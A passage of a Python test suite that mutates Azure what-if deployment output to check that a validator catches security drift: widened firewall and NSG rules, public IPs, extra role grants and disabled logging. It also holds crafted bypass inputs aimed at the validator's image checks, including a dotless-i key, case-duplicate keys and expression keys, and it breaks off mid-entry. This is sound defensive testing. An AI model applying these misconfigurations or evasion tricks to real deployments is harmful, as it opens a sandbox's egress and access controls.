    r["changes"].append(_unsupported_dns_change(f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other", "zone"))


def _wi_unsupported_dns_wrong_shape(r):
    """The reason names the zone, but the resource id is of another type."""
    change = _unsupported_dns_change(_rg_id(r), "zone", rtype="Microsoft.Network/privateDnsZones/virtualNetworkLinks")
    r["changes"] = [c for c in r["changes"] if c["changeType"] != "Unsupported"] + [change]


def _wi_unsupported_dns_wrong_type(r):
    """A payload type that is not the named symbol's."""
    change = _unsupported_dns_change(_rg_id(r), "zone")
    change["after"] = {"type": "Microsoft.Network/publicIPAddresses"}
    r["changes"] = [c for c in r["changes"] if c["changeType"] != "Unsupported"] + [change]


def _wi_gateway_dns_link_dropped(r):
    """Drop the gateway DNS zone's VNet link, Unsupported (first deploy) or resolved (deployed)."""
    r["changes"] = [c for c in r["changes"] if not (
        ("unsupportedReason" in c and "resources.vnetLink'" in c["unsupportedReason"])
        or ((c.get("after") or {}).get("type") == GATEWAY_DNS_TYPES["vnetLink"]
            and f"/privateDnsZones/{PRIVATE_DNS_ZONE}/" not in c["after"]["id"]))]


# ---- WI#16: firewall, routes, DNS resolver policy, flow log, probe job, workspaces


def _wi_rcg(r, name: str) -> dict:
    return _after_named(r, "Microsoft.Network/firewallPolicies/ruleCollectionGroups", name)["properties"]


def _wi_fw(r) -> dict:
    return _after_of(r, "Microsoft.Network/azureFirewalls")["properties"]


def _wi_fw_wildcard(r):
    _wi_rcg(r, "rcg-platform")["ruleCollections"][0]["rules"][0]["targetFqdns"].append("*.blob.core.windows.net")


def _wi_fw_extra_rule(r):
    rules = _wi_rcg(r, "rcg-platform")["ruleCollections"][0]["rules"]
    rules.append({**copy.deepcopy(rules[0]), "name": "sandbox-extra", "targetFqdns": ["example.com"]})


def _wi_fw_deny_all_allows(r):
    _wi_rcg(r, "rcg-deny-all")["ruleCollections"][0]["action"]["type"] = "Allow"


def _wi_fw_network_rule(r):
    _wi_rcg(r, "rcg-platform")["ruleCollections"][0]["rules"].append(
        {"name": "sandbox-any", "ruleType": "NetworkRule", "sourceAddresses": ["*"], "destinationAddresses": ["*"],
         "destinationPorts": ["*"], "ipProtocols": ["Any"]})


def _wi_fw_on_sandbox_subnet(r):
    ipc = _wi_fw(r)["ipConfigurations"][0]["properties"]
    ipc["subnet"]["id"] = ipc["subnet"]["id"].replace(FW_SUBNET_NAME, SANDBOX_SUBNET_NAME)


def _wi_fw_public_ip_unattached(r):
    _wi_fw(r)["managementIpConfiguration"]["properties"]["publicIPAddress"]["id"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/publicIPAddresses/pip-other")


def _wi_fw_private_ip_off_route(r):
    _wi_fw(r)["ipConfigurations"][0]["properties"]["privateIPAddress"] = "10.40.3.5"


def _wi_fw_policy_standard(r):
    _after_of(r, "Microsoft.Network/firewallPolicies")["properties"]["sku"]["tier"] = "Standard"


def _wi_route_table(r, name: str = SANDBOX_RT) -> dict:
    return _after_named(r, "Microsoft.Network/routeTables", name)["properties"]


def _wi_route_default_removed(r):
    rt = _wi_route_table(r)
    rt["routes"] = [x for x in rt["routes"] if x["name"] != "default-to-firewall"]


def _wi_route_over_endpoints(r):
    _wi_route_table(r)["routes"].append({"name": "pe-subnet-via-firewall", "properties": {
        "addressPrefix": EXPECTED_MAIN_PARAMS["privateEndpointSubnetPrefix"], "nextHopType": "VirtualAppliance",
        "nextHopIpAddress": EXPECTED_FIREWALL_PRIVATE_IP}})


def _wi_route_propagation(r):
    _wi_route_table(r)["disableBgpRoutePropagation"] = False


def _wi_route_table_detached(r):
    del _wi_vnet_subnets(r)[SANDBOX_SUBNET_NAME]["properties"]["routeTable"]


def _wi_firewall_subnet_nsg(r):
    _wi_vnet_subnets(r)[FW_SUBNET_NAME]["properties"]["networkSecurityGroup"] = {"id": "x"}


def _wi_dns_list(r, name: str) -> list:
    return _after_named(r, "Microsoft.Network/dnsResolverDomainLists", name)["properties"]["domains"]


def _wi_dns_rule(r, name: str) -> dict:
    return _after_named(r, "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules", name)["properties"]


def _wi_dns_block_all_action(action: str):
    def mutate(r):
        _wi_dns_rule(r, "block-all")["action"]["actionType"] = action
    return mutate


def _wi_dns_policy_unlinked(r):
    _wi_drop_type(r, "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks")


def _wi_dns_link_other_vnet(r):
    _after_of(r, "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks")["properties"]["virtualNetwork"]["id"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/virtualNetworks/vnet-other")


def _wi_privatelink_internet_fallback(r):
    _wi_acr_link(r)["properties"]["resolutionPolicy"] = "NxDomainRedirect"


def _wi_flow_log(r) -> dict:
    return _after_of(r, "Microsoft.Network/networkWatchers/flowLogs")["properties"]


def _wi_flow_log_other_subnet(r):
    fl = _wi_flow_log(r)
    fl["targetResourceId"] = fl["targetResourceId"].replace(SANDBOX_SUBNET_NAME, ACA_SUBNET_NAME)


def _wi_storage(r) -> dict:
    return _after_of(r, "Microsoft.Storage/storageAccounts")["properties"]


def _wi_storage_acl_allow(r):
    _wi_storage(r)["networkAcls"]["defaultAction"] = "Allow"


def _wi_create_in_network_watcher_rg(r):
    _add_create(r, "Microsoft.Network/networkWatchers/connectionMonitors",
                f"/subscriptions/{_FAKE_SUB}/resourceGroups/{_const('networkWatcherResourceGroupName')}/providers/"
                f"Microsoft.Network/networkWatchers/{_network_watcher_name()}/connectionMonitors/sneaky")


def _wi_job(r) -> dict:
    return _after_of(r, "Microsoft.App/jobs")


def _wi_job_image(r):
    _wi_job(r)["properties"]["template"]["containers"][0]["image"] = "mcr.microsoft.com/azurelinux/base/core:3.0"


def _wi_job_identity(r):
    _wi_job(r)["identity"] = {"type": "SystemAssigned"}


def _wi_job_in_gateway_env(r):
    jp = _wi_job(r)["properties"]
    jp["environmentId"] = jp["environmentId"].replace(SANDBOX_ENV, GATEWAY_ENV)


def _wi_second_job(r):
    job = _wi_job(r)
    _add_create(r, "Microsoft.App/jobs", job["id"] + "-2")


def _wi_cap_alert_disabled(r):
    _after_of(r, "Microsoft.Insights/scheduledQueryRules")["properties"]["enabled"] = False


def _wi_diag_on(r, rid_part: str) -> dict:
    (diag,) = [c["after"] for c in r["changes"] if (c.get("after") or {}).get("type") == "Microsoft.Insights/diagnosticSettings"
               and rid_part in c["after"]["id"]]
    return diag["properties"]


def _wi_sandbox_logs_to(workspace: str):
    def mutate(r):
        props = _wi_diag_on(r, f"/managedEnvironments/{SANDBOX_ENV}/")
        props["workspaceId"] = props["workspaceId"].replace(SANDBOX_WORKSPACE, workspace)
    return mutate


def _wi_firewall_diag_not_dedicated(r):
    _wi_diag_on(r, f"/azureFirewalls/{FIREWALL_NAME}/")["logAnalyticsDestinationType"] = None


# ---- WI#27: the push host, AcrPush, build egress, image references


def _wi_vm(r) -> dict:
    return _after_of(r, "Microsoft.Compute/virtualMachines")


def _wi_nic_ipconfig(r) -> dict:
    return _after_of(r, "Microsoft.Network/networkInterfaces")["properties"]["ipConfigurations"][0]["properties"]


def _wi_push_host_public_ip(r):
    _wi_nic_ipconfig(r)["publicIPAddress"] = {"id": _rg_id(r) + "/providers/Microsoft.Network/publicIPAddresses/pip-push"}


def _wi_push_host_in_sandbox_subnet(r):
    ipc = _wi_nic_ipconfig(r)
    ipc["subnet"]["id"] = ipc["subnet"]["id"].replace(BUILD_SUBNET_NAME, SANDBOX_SUBNET_NAME)


def _wi_push_host_os(r) -> dict:
    return _wi_vm(r)["properties"]["osProfile"]["linuxConfiguration"]


def _wi_push_host_gets_gateway_identity(r):
    gateway = next(c["after"]["id"] for c in r["changes"] if (c.get("after") or {}).get("name") == "id-fap-gateway")
    _wi_vm(r)["identity"]["userAssignedIdentities"][gateway] = {}


def _wi_push_identity_on_job(r):
    push = next(c["after"]["id"] for c in r["changes"] if (c.get("after") or {}).get("name") == PUSH_IDENTITY_NAME)
    _wi_job(r)["identity"] = {"type": "UserAssigned", "userAssignedIdentities": {push: {}}}


def _wi_acrpush_for_gateway_identity(r):
    gw = next(c["after"] for c in r["changes"] if (c.get("after") or {}).get("name") == "id-fap-gateway")
    marks = {gw["id"].lower(), str((gw.get("properties") or {}).get("principalId", gw["id"])).lower()}
    for c in r["changes"]:
        a = c.get("after") or {}
        if a.get("type") == "Microsoft.Authorization/roleAssignments" and any(
                m in str(a["properties"]["principalId"]).lower() for m in marks):
            a["properties"]["roleDefinitionId"] = a["properties"]["roleDefinitionId"].replace(ACR_PULL_ROLE_ID, ACR_PUSH_ROLE_ID)


def _wi_acrpush_at_rg_scope(r):
    sandbox = _wi_registry(r, "sandbox")["id"]
    for c in r["changes"]:
        a = c.get("after") or {}
        if a.get("type") == "Microsoft.Authorization/roleAssignments" and a["id"].startswith(sandbox + "/"):
            a["id"] = a["id"].replace(sandbox, _rg_id(r))
            c["resourceId"] = a["id"]


def _wi_build_subnet_delegated(r):
    _wi_vnet_subnets(r)[BUILD_SUBNET_NAME]["properties"]["delegations"] = [
        {"name": "Microsoft.App.environments", "properties": {"serviceName": "Microsoft.App/environments"}}]


def _wi_build_nsg_ssh_inbound(r):
    nsg = _after_named(r, "Microsoft.Network/networkSecurityGroups", BUILD_NSG)
    nsg["properties"]["securityRules"].append({"name": "AllowSshInbound", "properties": {
        "direction": "Inbound", "access": "Allow", "priority": 100, "protocol": "Tcp", "sourceAddressPrefix": "*",
        "sourcePortRange": "*", "destinationAddressPrefix": EXPECTED_MAIN_PARAMS["buildSubnetPrefix"],
        "destinationPortRange": "22"}})


def _wi_firewall_build_docker_hub(r):
    _wi_rcg(r, "rcg-build")["ruleCollections"][0]["rules"][0]["targetFqdns"].append("registry-1.docker.io")


def _wi_build_subnet_default_outbound(r):
    _wi_vnet_subnets(r)[BUILD_SUBNET_NAME]["properties"]["defaultOutboundAccess"] = True


def _wi_push_host_cloud_init(text: str):
    def mutate(r):
        _wi_vm(r)["properties"]["osProfile"]["customData"] = base64.b64encode(text.encode()).decode()
    return mutate


def _wi_image_under_another_key(r):
    _wi_job(r)["properties"]["template"]["containers"][0]["imageName"] = "mcr.microsoft.com/k8se/quickstart:latest"


def _wi_image_uppercase_host_in_a_job(r):
    _wi_job(r)["properties"]["template"]["containers"][0]["env"] = [
        {"name": "BASE", "value": "MCR.microsoft.com/k8se/quickstart:latest"}]


def _wi_expression_key_in_a_job(r):
    _wi_job(r)["properties"]["template"]["containers"][0]["[format('{0}', 'image')]"] = "x"


def _wi_job_template(r) -> dict:
    return _wi_job(r)["properties"]["template"]


# Fix round 3 (security M1/M2/M8, reviewer F1): the what-if image loop reads keys case-insensitively
# and admits no expression in a Microsoft.App payload.
def _wi_init_containers_cased_with_a_tag(r):
    _wi_job_template(r)["InitContainers"] = [{"name": "init", "image": "mcr.microsoft.com/k8se/quickstart:latest"}]


def _wi_init_containers_unresolved_reference(r):
    _wi_job_template(r)["InitContainers"] = (
        "[reference(resourceId('Microsoft.Resources/deployments', 'fap-poc-flow-log-storage'), '2025-04-01').outputs.init.value]")


def _wi_duplicate_case_key(r):
    _wi_job_template(r)["containers"][0]["Command"] = ["sh", "-c", "echo replaced"]


def _wi_dotless_i_image_key(r):
    _wi_job_template(r)["initContainers"] = [{"name": "init", "\u0131mage": "alpine:3"}]


def _wi_registry_less_init_image(r):
    _wi_job_template(r)["InitContainers"] = [{"name": "init", "image": "alpine:3"}]


def _wi_image_by_tag_anywhere(r):
    _after_of(r, "Microsoft.Storage/storageAccounts")["tags"] = {"image": "mcr.microsoft.com/k8se/quickstart:latest"}


WHAT_IF_NEGATIVES = {
    "extra-create-public-ip": (_wi_extra_public_ip, r"what-if inventory drifted"),
    "delete": (_wi_delete, r"^Delete: "),
    "unsupported": (_wi_unsupported, r"^Unsupported: "),
    "create-outside-rg": (_wi_outside_rg, r"outside rg-fap-agent-poc"),
    "modify-without-after": (_wi_modify_without_after, r"Modify without an `after` payload"),
    "owner-role": (_wi_owner_role, r"role is not AcrPull"),
    "nsg-rule-widened": (_wi_nsg_widened, r"Outbound AllowPlatformAzureMonitorOutbound: .*'Internet'"),
    "diag-extra-storage-sink": (_wi_diag_storage_sink, r"diagnostic setting has an extra sink: storageAccountId"),
    "diag-console-logs-disabled": (_wi_diag_console_disabled,
                                   r"diagnostic log categories drifted: .*'ContainerAppConsoleLogs': False"),
    "mtls-off": (_wi_mtls_off, r"mTLS between apps is off"),
    "env-zone-redundant": (_wi_zone_redundant, r"environment zone redundancy drifted: True"),
    "env-dedicated-workload-profile": (_wi_dedicated_profile, r"workload profiles drifted: \['Consumption', 'D32'\]"),
    "env-log-analytics-destination": (_wi_log_analytics_destination, r"app logs configuration drifted"),
    "acr-admin-user-enabled": (_wi_acr_admin_user, r"gateway registry admin user is enabled: True"),
    "acr-sku-changed": (_wi_acr_sku, r"gateway registry SKU drifted: \{'name': 'Basic'\}"),
    # WI#17: the registry's only path is its private endpoint.
    "acr-public-network-access": (_wi_acr_public_access,
                                  r"gateway registry public network access is not disabled: [']Enabled[']"),
    "acr-public-network-access-unset": (_wi_acr_public_access_unset,
                                        r"gateway registry public network access is not disabled: None"),
    "acr-trusted-service-bypass": (_wi_acr_bypass, r"gateway registry trusted-service bypass is not None: 'AzureServices'"),
    "acr-anonymous-pull": (_wi_acr_anonymous_pull, r"gateway registry properties drifted: anonymousPullEnabled=True"),
    "pe-removed": (_wi_pe_removed, r"what-if inventory drifted: (?!.*'Microsoft.Network/privateEndpoints')"),
    "pe-targets-other-registry": (_wi_pe_other_target, r"private endpoint does not target a PoC registry: .*acrother"),
    "pe-other-group-id": (_wi_pe_other_group, r"gateway private endpoint groupIds drifted: \['registry_data_westeurope'\]"),
    "pe-manual-connection": (_wi_pe_manual_connection, r"private endpoint connections drifted"),
    "pe-in-aca-subnet": (_wi_pe_in_aca_subnet,
                         r"gateway private endpoint is not in the private-endpoint subnet: .*snet-aca-infra"),
    "pe-global-location": (_wi_pe_global, r"resource placed outside swedencentral: .*privateEndpoints/.* location=global"),
    "dns-zone-unlinked": (_wi_dns_unlinked, r"what-if inventory drifted"),
    "dns-zone-linked-to-other-vnet": (_wi_dns_other_vnet, r"private DNS zone is not linked to the PoC VNet: .*vnet-other"),
    "dns-auto-registration": (_wi_dns_registration, r"private DNS zone link drifted: registrationEnabled=True"),
    "dns-zone-group-other-zone": (_wi_dns_zone_group_other_zone, r"gateway private DNS zone group drifted: .*rg-other"),
    "dns-zone-in-region": (_wi_dns_zone_regional, r"resource placed outside global: .*privateDnsZones/.* location=swedencentral"),
    "nsg-acr-service-tag-readded": (lambda r: _wi_nsg_add_outbound(r, "AllowPlatformAcrPullOutbound",
                                                                   "AzureContainerRegistry.SwedenCentral", 240),
                                    r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowPlatformAcrPullOutbound'"),
    "nsg-storage-service-tag-added": (lambda r: _wi_nsg_add_outbound(r, "AllowStorageOutbound", "Storage.SwedenCentral", 250),
                                      r"nsg-fap-aca-infra Outbound rules drifted: .*'AllowStorageOutbound'"),
    "nsg-pe-rule-whole-vnet": (lambda r: _wi_pe_rule_to(r, EXPECTED_MAIN_PARAMS["vnetAddressPrefix"]),
                               r"Outbound AllowAcrRegistryEndpointOutbound: .*'10\.40\.0\.0/16'"),
    "nsg-pe-rule-whole-pe-subnet": (lambda r: _wi_pe_rule_to(r, EXPECTED_MAIN_PARAMS["privateEndpointSubnetPrefix"]),
                                    r"Outbound AllowAcrRegistryEndpointOutbound: .*'10\.40\.1\.0/27'"),
    "nsg-extra-endpoint-ip-rule": (lambda r: _wi_nsg_add_outbound(r, "AllowAcrExtraEndpointOutbound", "10.40.1.8", 152),
                                   r"Outbound rules drifted: .*'AllowAcrExtraEndpointOutbound'"),
    "acr-export-enabled": (_wi_acr_export_enabled, r"gateway registry export policy is not disabled: .enabled."),
    "pe-ip-outside-subnet": (_wi_pe_ip_outside_subnet,
                             r"gateway private endpoint IP configurations drifted: .*'10\.40\.0\.4'"),
    "pe-extra-ip-config": (_wi_pe_extra_ip_config, r"gateway private endpoint IP configurations drifted: .*'10\.40\.1\.8'"),
    "pe-ip-configs-removed": (_wi_pe_ip_configs_removed, r"gateway private endpoint IP configurations drifted: \[\]"),
    "pe-subnet-nsg-detached": (_wi_pe_subnet_nsg_detached,
                               r"subnet snet-private-endpoints is not bound to its NSG nsg-fap-private-endpoints"),
    "pe-subnet-policies-disabled": (_wi_pe_subnet_policies,
                                    r"private-endpoint subnet network policies drifted: [']Disabled[']"),
    "extra-subnet": (_wi_extra_subnet, r"subnets drifted: \['snet-aca-infra', 'snet-private-endpoints', 'snet-aca-sandbox', "
                                        r"'AzureFirewallSubnet', 'AzureFirewallManagementSubnet', 'snet-build', 'snet-other'\]"),
    "env-on-private-endpoint-subnet": (_wi_env_on_pe_subnet,
                                       r"environment subnet is not the pinned subnet: cae-fap-agent-poc: .*snet-private-endpoints"),
    "law-local-auth-enabled": (_wi_law_local_auth, r"workspace local auth is not disabled"),
    "system-assigned-identity": (_wi_system_assigned_identity, r"resource carries a managed identity block"),
    "env-foreign-subnet": (_wi_foreign_subnet, r"environment subnet is not the pinned subnet: .*vnet-other"),
    "env-shared-infrastructure-rg": (_wi_shared_infrastructure_rg,
                                     r"environment infrastructure resource group drifted: rg-shared-platform"),
    "law-sku-changed": (_wi_law_sku_read_back, r"workspace SKU drifted: .*'Standalone'"),
    # WI#24: the sandbox environment on its own subnet and NSG.
    "sandbox-env-on-gateway-subnet": (_wi_sandbox_env_on_gateway_subnet,
                                      r"environment subnet is not the pinned subnet: cae-fap-sandbox: .*snet-aca-infra"),
    "sandbox-env-shares-gateway-infrastructure-rg": (_wi_sandbox_env_shares_infra_rg,
                                                     r"environment infrastructure resource group drifted: rg-fap-agent-poc-aca-infra"),
    "sandbox-env-mtls-off": (_wi_sandbox_env_mtls_off, r"mTLS between apps is off: cae-fap-sandbox"),
    "sandbox-env-diag-missing": (_wi_sandbox_diag_missing, r"what-if inventory drifted: .*'Microsoft.Insights/diagnosticSettings': 3"),
    "sandbox-subnet-on-pe-nsg": (_wi_sandbox_subnet_on_nsg(PE_NSG),
                                 r"subnet snet-aca-sandbox is not bound to its NSG nsg-fap-aca-sandbox"),
    "sandbox-subnet-on-gateway-nsg": (_wi_sandbox_subnet_on_nsg(GATEWAY_NSG),
                                      r"subnet snet-aca-sandbox is not bound to its NSG nsg-fap-aca-sandbox"),
    "sandbox-nsg-internet-rule": (lambda r: _wi_nsg_add_outbound(r, "AllowSandboxWebOutbound", "Internet", 300, SANDBOX_NSG),
                                  r"sandbox NSG allows a forbidden destination: AllowSandboxWebOutbound -> Internet"),
    "sandbox-nsg-azurecloud-rule": (lambda r: _wi_nsg_add_outbound(r, "AllowSandboxAzureOutbound", "AzureCloud", 300,
                                                                   SANDBOX_NSG),
                                    r"sandbox NSG allows a forbidden destination: AllowSandboxAzureOutbound -> AzureCloud"),
    "sandbox-nsg-entra-rule": (lambda r: _wi_nsg_add_outbound(r, "AllowSandboxEntraIdOutbound", "AzureActiveDirectory", 220,
                                                              SANDBOX_NSG),
                               r"sandbox NSG allows a forbidden destination: AllowSandboxEntraIdOutbound -> AzureActiveDirectory"),
    "sandbox-nsg-mcr-tag-widened-to-internet": (
        _wi_sandbox_rule_to("AllowSandboxPlatformMcrOutbound", "Internet"),
        r"sandbox NSG allows a forbidden destination: AllowSandboxPlatformMcrOutbound -> Internet"),
    "sandbox-nsg-gateway-rule-whole-vnet": (_wi_sandbox_rule_to("AllowGatewayOutbound", EXPECTED_MAIN_PARAMS["vnetAddressPrefix"]),
                                            r"nsg-fap-aca-sandbox Outbound AllowGatewayOutbound: .*'10\.40\.0\.0/16'"),
    "sandbox-nsg-reaches-gateway-registry": (
        _wi_sandbox_rule_to("AllowSandboxAcrRegistryEndpointOutbound", EXPECTED_ENDPOINT_IPS["registryEndpointIp"]),
        r"nsg-fap-aca-sandbox Outbound AllowSandboxAcrRegistryEndpointOutbound: .*'10\.40\.1\.4'"),
    "sandbox-nsg-dns-any-port": (_wi_sandbox_dns_any_port, r"nsg-fap-aca-sandbox Outbound AllowSandboxAzureDnsOutbound: "),
    "gateway-nsg-inbound-from-whole-vnet": (_wi_gateway_inbound_from(EXPECTED_MAIN_PARAMS["vnetAddressPrefix"]),
                                            r"nsg-fap-aca-infra Inbound AllowSandboxToGatewayInbound: .*'10\.40\.0\.0/16'"),
    "pe-nsg-allows-outbound": (_wi_pe_nsg_allows_outbound,
                               r"nsg-fap-private-endpoints Outbound rules drifted: .*'AllowEndpointOutbound'"),
    # WI#24: the anonymous-pull sandbox registry, its endpoint, and no role assignment on it.
    "sandbox-acr-anonymous-pull-off": (_wi_sandbox_acr_anonymous_pull_off,
                                       r"sandbox registry properties drifted: anonymousPullEnabled=False"),
    "sandbox-acr-public-network-access": (_wi_sandbox_acr_public_access,
                                          r"sandbox registry public network access is not disabled: [']Enabled[']"),
    "sandbox-acr-admin-user": (_wi_sandbox_acr_admin_user, r"sandbox registry admin user is enabled: True"),
    "acrpull-on-sandbox-registry": (_wi_acrpull_on_sandbox_registry, r"role assignment not scoped to the registry: .*acrfapsandbox"),
    "sandbox-pe-on-gateway-endpoint-ips": (_wi_sandbox_pe_on_gateway_ips,
                                           r"sandbox private endpoint IP configurations drifted: .*'10\.40\.1\.4'"),
    "sandbox-pe-targets-gateway-registry": (_wi_sandbox_pe_targets_gateway_registry,
                                            r"gateway registry has more than one private endpoint: .*pe-acrfapsandbox"),
    "sandbox-pe-in-sandbox-subnet": (_wi_sandbox_pe_in_sandbox_subnet,
                                     r"sandbox private endpoint is not in the private-endpoint subnet: .*snet-aca-sandbox"),
    # The Unsupported exception is exactly the gateway DNS module before the gateway environment exists.
    "unsupported-gateway-dns-on-deployed-env": (_wi_unsupported_on_deployed_env,
                                                r"Unsupported gateway DNS changes on a deployed gateway environment"),
    "unsupported-dns-named-from-sandbox-env": (_wi_unsupported_from_sandbox_env, r"^Unsupported: .*cae-fap-sandbox"),
    "unsupported-other-module": (_wi_unsupported_other_module, r"^Unsupported: .*resources\.network\."),
    "unsupported-dns-id-in-other-rg": (_wi_unsupported_dns_in_other_rg, r"^Unsupported: .*rg-other"),
    "unsupported-dns-id-shape-not-the-symbol": (_wi_unsupported_dns_wrong_shape, r"^Unsupported: .*virtualNetworkLinks"),
    "unsupported-dns-payload-type-not-the-symbol": (_wi_unsupported_dns_wrong_type, r"^Unsupported: .*publicIPAddresses"),
    "gateway-dns-link-missing": (_wi_gateway_dns_link_dropped,
                                 r"gateway DNS what-if drifted: Unsupported|what-if inventory drifted"),
    # WI#16: the firewall, its rules and its public IPs.
    "firewall-wildcard-over-customer-zone": (_wi_fw_wildcard,
                                             r"wildcard FQDN over a customer-nameable zone: \*\.blob\.core\.windows\.net"),
    "firewall-extra-application-rule": (_wi_fw_extra_rule, r"firewall rules drifted: rcg-platform: .*'sandbox-extra'"),
    "firewall-deny-all-removed": (lambda r: r.__setitem__("changes", [
        c for c in r["changes"] if not (c.get("after") or {}).get("id", "").endswith("/ruleCollectionGroups/rcg-deny-all")]),
        r"what-if inventory drifted: .*'Microsoft.Network/firewallPolicies/ruleCollectionGroups': 2"),
    "firewall-deny-all-allows": (_wi_fw_deny_all_allows, r"firewall allow rule deny-all targets every FQDN"),
    "firewall-network-rule": (_wi_fw_network_rule, r"firewall rule sandbox-any is not an application rule: NetworkRule"),
    "firewall-on-sandbox-subnet": (_wi_fw_on_sandbox_subnet,
                                   r"firewall data IP configuration is not on AzureFirewallSubnet: .*snet-aca-sandbox"),
    "public-ip-unattached": (_wi_fw_public_ip_unattached, r"public IP not attached to the firewall: .*pip-afw-fap-agent-poc-mgmt"),
    "firewall-private-ip-not-next-hop": (_wi_fw_private_ip_off_route,
                                         r"firewall private IP 10\.40\.3\.5 is not the routes' next hop 10\.40\.3\.4"),
    "firewall-policy-standard": (_wi_fw_policy_standard, r"firewall policy drifted: \{'tier': 'Standard'\}"),
    # WI#16: routes and the firewall subnets.
    "route-default-removed": (_wi_route_default_removed, r"route table rt-fap-aca-sandbox routes drifted"),
    "route-widened-over-registry-endpoints": (_wi_route_over_endpoints,
                                              r"route wider than /32 covers registry endpoints: rt-fap-aca-sandbox "
                                              r"pe-subnet-via-firewall 10\.40\.1\.0/27"),
    "route-propagation-on": (_wi_route_propagation, r"route table rt-fap-aca-sandbox propagates gateway routes"),
    "route-table-detached": (_wi_route_table_detached,
                             r"subnet snet-aca-sandbox is not bound to its route table rt-fap-aca-sandbox"),
    "firewall-subnet-nsg": (_wi_firewall_subnet_nsg, r"firewall subnet AzureFirewallSubnet drifted: sets \['networkSecurityGroup'\]"),
    # WI#16: the DNS resolver policy.
    "dns-policy-unlinked": (_wi_dns_policy_unlinked,
                            r"what-if inventory drifted: (?!.*'Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks')"),
    "dns-policy-linked-to-other-vnet": (_wi_dns_link_other_vnet, r"DNS policy is not linked to the PoC VNet: .*vnet-other"),
    "dns-block-all-alert": (_wi_dns_block_all_action("Alert"), r"'\.' is not Block: Alert \(block-all\)"),
    "dns-block-all-allow": (_wi_dns_block_all_action("Allow"), r"'\.' is not Block: Allow \(block-all\)"),
    "dns-parent-entry-azurecr-io": (lambda r: _wi_dns_list(r, "dnsdl-fap-allow").append("azurecr.io."),
                                    r"DNS allowlist entry 'azurecr\.io\.' is or contains the customer-nameable zone azurecr\.io"),
    "dns-allowlist-extra-name": (lambda r: _wi_dns_list(r, "dnsdl-fap-allow").append("example.com."),
                                 r"DNS allowlist drifted: \['example\.com\.'\]"),
    "dns-block-list-narrowed": (lambda r: _wi_dns_list(r, "dnsdl-fap-block-all").__setitem__(0, "example.com."),
                                r"no rule blocks '\.'"),
    "privatelink-link-internet-fallback": (_wi_privatelink_internet_fallback,
                                           r"private DNS zone link falls back to internet resolution: [']NxDomainRedirect[']"),
    # WI#16: the flow log and its storage; nothing else outside the PoC resource group.
    "flow-log-other-subnet": (_wi_flow_log_other_subnet, r"flow log is not on snet-aca-sandbox: .*snet-aca-infra"),
    "flow-log-disabled": (lambda r: _wi_flow_log(r).__setitem__("enabled", False), r"flow log drifted: \(False"),
    "storage-shared-key-on": (lambda r: _wi_storage(r).__setitem__("allowSharedKeyAccess", True),
                              r"flow-log storage drifted: allowSharedKeyAccess=True"),
    "storage-network-acl-allow": (_wi_storage_acl_allow, r"flow-log storage drifted: networkAcls=.*'Allow'"),
    "create-in-network-watcher-rg": (_wi_create_in_network_watcher_rg, r"outside rg-fap-agent-poc: .*connectionMonitors/sneaky"),
    # WI#16: the probe job.
    "probe-job-unpinned-image": (_wi_job_image, r"probe job image drifted: \['mcr\.microsoft\.com/azurelinux/base/core:3\.0'\]"),
    "probe-job-identity": (_wi_job_identity, r"resource carries a managed identity block: .*jobs/job-fap-egress-probe"),
    "probe-job-in-gateway-env": (_wi_job_in_gateway_env, r"probe job is not in the sandbox environment: .*cae-fap-agent-poc"),
    "second-job": (_wi_second_job, r"what-if inventory drifted: .*'Microsoft.App/jobs': 2"),
    # WI#16: the workspaces' cap alerts, and where the logs go.
    "cap-alert-disabled": (_wi_cap_alert_disabled, r"cap alert drifted: log-fap-agent-poc: \(False"),
    "sandbox-env-logs-to-gateway-workspace": (_wi_sandbox_logs_to(GATEWAY_WORKSPACE),
                                              r"diagnostic setting of cae-fap-sandbox sends to .*log-fap-agent-poc, not log-fap-sandbox-console"),
    "sandbox-env-logs-to-evidence-workspace": (_wi_sandbox_logs_to(EGRESS_WORKSPACE),
                                               r"diagnostic setting of cae-fap-sandbox sends to .*log-fap-sandbox-egress, not "
                                               r"log-fap-sandbox-console"),
    "dns-diag-not-dedicated": (lambda r: _wi_diag_on(r, f"/dnsResolverPolicies/{DNS_POLICY}/").__setitem__(
        "logAnalyticsDestinationType", None), r"diagnostic setting destination type drifted: dnspol-fap-agent-poc: None"),
    "firewall-diag-not-dedicated": (_wi_firewall_diag_not_dedicated,
                                    r"diagnostic setting destination type drifted: afw-fap-agent-poc: None"),
    # ---- WI#27
    "push-host-public-ip": (_wi_push_host_public_ip, r"push host NIC carries a public IP"),
    "push-host-in-sandbox-subnet": (_wi_push_host_in_sandbox_subnet, r"push host NIC is not in snet-build"),
    "push-host-password-login": (lambda r: _wi_push_host_os(r).__setitem__("disablePasswordAuthentication", False),
                                 r"push host allows password login: False"),
    "push-host-image-latest": (lambda r: _wi_vm(r)["properties"]["storageProfile"]["imageReference"].__setitem__(
        "version", "latest"), r"push host OS image is not pinned by version: .latest."),
    "push-host-no-encryption-at-host": (lambda r: _wi_vm(r)["properties"]["securityProfile"].__setitem__(
        "encryptionAtHost", False), r"push host security profile drifted"),
    "push-host-gets-gateway-identity": (_wi_push_host_gets_gateway_identity, r"push host identity drifted"),
    "push-identity-on-the-probe-job": (_wi_push_identity_on_job, r"resource carries a managed identity block: .*jobs"),
    "acrpush-for-the-gateway-identity": (_wi_acrpush_for_gateway_identity, r"role is not AcrPull: .*8311e382"),
    "acrpush-at-resource-group-scope": (_wi_acrpush_at_rg_scope, r"AcrPush not scoped to a registry"),
    "build-subnet-delegated": (_wi_build_subnet_delegated, r"push host subnet is delegated"),
    "build-nsg-ssh-inbound": (_wi_build_nsg_ssh_inbound, r"nsg-fap-build Inbound rules drifted"),
    "firewall-build-docker-hub": (_wi_firewall_build_docker_hub, r"firewall rules drifted: rcg-build: .*registry-1\.docker\.io"),
    "image-by-tag-anywhere": (_wi_image_by_tag_anywhere,
                              r"image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 1
    "build-subnet-default-outbound-access": (_wi_build_subnet_default_outbound,
